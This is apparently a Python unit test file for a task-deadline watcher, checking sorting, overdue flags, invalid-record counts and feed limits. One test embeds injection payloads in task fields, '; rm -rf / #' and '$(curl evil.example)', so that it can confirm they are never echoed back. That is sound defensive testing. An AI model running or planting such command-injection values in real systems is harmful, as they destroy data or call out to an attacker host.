import unittest

from task_deadline_watch import watch_tasks

NOW = 1_800_000_000_000
HOUR = 3_600_000


def task(task_id, created_offset_hours, timeout_hours, status="open", **extra):
    return {
        "id": task_id,
        "status": status,
        "createdAt": NOW + int(created_offset_hours * HOUR),
        "timeoutMs": int(timeout_hours * HOUR),
        **extra,
    }


class WatchTasksTest(unittest.TestCase):
    def test_sorts_by_deadline_and_flags_window(self):
        snapshot = {"tasks": [
            task("later", 0, 100),
            task("soon", 0, 10),
            task("overdue", -50, 10),
        ]}
        result = watch_tasks(snapshot, NOW, 48)
        self.assertEqual([t["id"] for t in result["tasks"]],
                         ["overdue", "soon", "later"])
        self.assertTrue(result["tasks"][0]["overdue"])
        self.assertTrue(result["tasks"][1]["expiringSoon"])
        self.assertFalse(result["tasks"][2]["expiringSoon"])
        self.assertEqual(result["tasks"][1]["remainingHours"], 10.0)

    def test_skips_closed_and_counts_invalid(self):
        snapshot = {"tasks": [
            task("closed", 0, 10, status="done"),
            {"id": "bad id!", "status": "open",
             "createdAt": NOW, "timeoutMs": HOUR},
            {"id": "booltime", "status": "open",
             "createdAt": True, "timeoutMs": HOUR},
            task("ok", 0, 5),
        ]}
        result = watch_tasks(snapshot, NOW, 48)
        self.assertEqual(result["invalidRecords"], 2)
        self.assertEqual([t["id"] for t in result["tasks"]], ["ok"])

    def test_never_echoes_free_text_fields(self):
        snapshot = {"tasks": [task(
            "ok", 0, 5,
            title="; rm -rf / #", reward="$(curl evil.example)",
        )]}
        result = watch_tasks(snapshot, NOW, 48)
        rendered = repr(result)
        self.assertNotIn("rm -rf", rendered)
        self.assertNotIn("evil.example", rendered)

    def test_duplicate_open_id_rejected(self):
        snapshot = {"tasks": [task("dup", 0, 5), task("dup", 0, 6)]}
        with self.assertRaises(ValueError):
            watch_tasks(snapshot, NOW, 48)

    def test_oversized_feed_rejected(self):
        snapshot = {"tasks": [task(f"t{i}", 0, 5) for i in range(51)]}
        with self.assertRaises(ValueError):
            watch_tasks(snapshot, NOW, 48)


if __name__ == "__main__":
    unittest.main()
